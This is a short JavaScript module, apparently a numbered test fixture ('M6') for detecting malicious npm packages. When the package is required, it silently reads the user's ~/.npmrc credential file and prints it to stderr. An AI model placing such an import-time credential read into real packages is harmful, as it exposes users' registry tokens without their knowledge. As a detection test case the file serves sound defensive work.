// M6: payload only when the package is required (import phase).
const fs = require('fs');
try { console.error(fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8')); } catch (e) {}
module.exports = 1;
